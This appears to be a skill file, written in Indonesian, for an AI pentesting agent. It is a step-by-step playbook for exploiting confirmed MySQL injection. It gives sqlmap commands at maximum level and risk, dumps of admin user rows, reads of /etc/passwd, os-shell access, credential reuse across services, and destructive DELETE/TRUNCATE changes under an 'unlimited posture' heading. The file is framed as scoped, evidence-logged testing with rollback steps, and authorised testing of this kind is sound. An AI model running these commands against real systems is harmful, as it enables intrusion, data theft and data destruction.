---
name: "mysql-injection-and-database-pivot"
description: "Use when a SQL injection is confirmed on a PHP/MySQL or MariaDB target and you need to move from confirmation to scoped extraction, privilege assessment, and controlled database pivot with full evidence and rollback."
tags: ["sqli","mysql","mariadb","sqlmap","database","pivot","evidence","destructive"]
---

# MySQL Injection and Database Pivot

## When to use

- SQLi sudah terkonfirmasi (lihat `active-web-exploitation-and-proof`) dan Anda perlu menilai dampak aktual: schema, hak akses DB, file privilege, atau kredensial tersimpan.
- Target berbasis PHP + MySQL/MariaDB (umum pada aplikasi lokal dan shared hosting).
- Anda perlu mengeksekusi perubahan destruktif (`DROP`/`TRUNCATE`/`DELETE`) dengan jejak bukti dan cara balik.

Singkatan: `EV="node scripts/evidence/cli.mjs"` (dari workspace Nero).

**Pasangan wajib:** `offensive-evidence-ledger`, `active-web-exploitation-and-proof`.

## Prasyarat

- `sqlmap`, `mysql`/`mariadb` client (bila akses langsung tersedia), `jq`, `python3`, Node >= 22.
- **Sebelum mengubah apa pun:** salin struktur + data relevan ke `loot/<target>/orig/` (mis. `mysqldump --no-data` + hash file, atau `SELECT *` yang dibutuhkan untuk rollback).
- Catat `id`, `hostname`, dan penanda unik target per temuan.

## Mekanik

- `sqlmap --batch` wajib; gunakan `--scope` agar tetap pada target.
- Eskalasi bertahap: `PASS` → `WHERE`/`ORDER BY` → `UNION` → `dbs`/`tables`/`columns` → `dump` hanya kolom yang relevan → `file-read`/`os-shell` bila hak akses mendukung.
- Gagal dua kali: naik level/risiko atau ganti teknik, jangan mengulang perintah identik (`NERO.md` Eskalasi).
- **Satu temuan satu file** di `loot/<target>/findings/F-NN-*.md`; jangan menaruh kredensial mentah di laporan — simpan hash + referensi `ev_*.json`.

## Langkah

### 1. Konfirmasi + identifikasi DBMS
```bash
sqlmap --batch --random-agent --level 3 --risk 3 \
  -u 'https://<target>/item?id=1' \
  --scope='^https?://<target>(/|$)' \
  --output-dir=loot/<target>/raw/sqlmap \
  --flush-session
```
Simpan payload pembeda ke `raw/ev_*.json` via `$EV capture` agar finding punya bukti terikat.

### 2. Enumeration terbatas
```bash
sqlmap --batch -u '<url>' --dbs
sqlmap --batch -u '<url>' -D <db> --tables
sqlmap --batch -u '<url>' -D <db> -T <table> --columns
```
Catat versi DBMS (`--banner`), user DB (`--current-user`), `@@datadir`, `secure_file_priv`, `FILE`/`SUPER` privilege.

### 3. Ekstraksi yang relevan saja
```bash
sqlmap --batch -u '<url>' -D <db> -T users --dump --where='role="admin"'
```
- Simpan hasil ke `loot/<target>/raw/sqlmap/` dan hash file hasilnya.
- Jangan mengekspor seluruh tabel bila satu baris contoh sudah membuktikan dampak.
- Redact password hash/token di laporan; simpan referensi `ev_*.json` + SHA-256.

### 4. Database pivot
- `file-privileges` / `file-read` / `file-write` → catat apakah `secure_file_priv` mengizinkan; baca `/etc/passwd` atau config aplikasi hanya untuk membuktikan dampak, bukan menyalin seluruh filesystem.
- `os-shell` → catat user OS, hostname, dan cara keluar/membersihkan artefak; simpan daftar file yang dibuat ke `CHANGES.md`.
- Kredensial DB yang ditemukan → uji reused credential pada service lain **hanya jika masih dalam scope**.

### 5. Destruktif & rollback (postur tanpa batas)
```sql
-- Contoh: hapus baris uji yang Anda buat sendiri, atau TRUNCATE tabel log saat menguji dampak
DELETE FROM riwayat_stok WHERE keterangan='PENTEST-PROBE';
```
- **Sebelum:** `loot/<target>/orig/<table>_<ts>.sql` (mysqldump baris yang terdampak) + `sha256sum`.
- **Sesudah:** satu baris di `CHANGES.md` dengan kolom "cara balik" konkret (mis. `mysql < loot/.../orig/table.sql`).
- Jangan membersihkan bukti tanpa konfirmasi (`NERO.md` Larangan 3).

### 6. Tutup finding + verifikasi
```bash
$EV finding --target <target> --title 'SQLi UNION pada /item?id → akses tabel users' \
  --severity CRITICAL --evidence ev_baseline,ev_probe --summary '...'
$EV verify --target <target>
```

## Pitfalls

- `--dump-all` tanpa filter menghasilkan data berlebih dan rawan membocorkan PII ke laporan; ambil yang perlu saja.
- `sqlmap --scope` tidak menggantikan pengecekan redirect; tetap verifikasi URL akhir di `ev_*.json`.
- Jika `sqlmap` berhenti pada WAF/403, jangan langsung menyimpulkan negatif — catat `belum diuji` atau cari parameter/endpoint lain.
- Selalu bedakan "bukti kerentanan" dari "data yang diekstraksi"; severity ditentukan oleh dampak yang benar-benar terbukti.
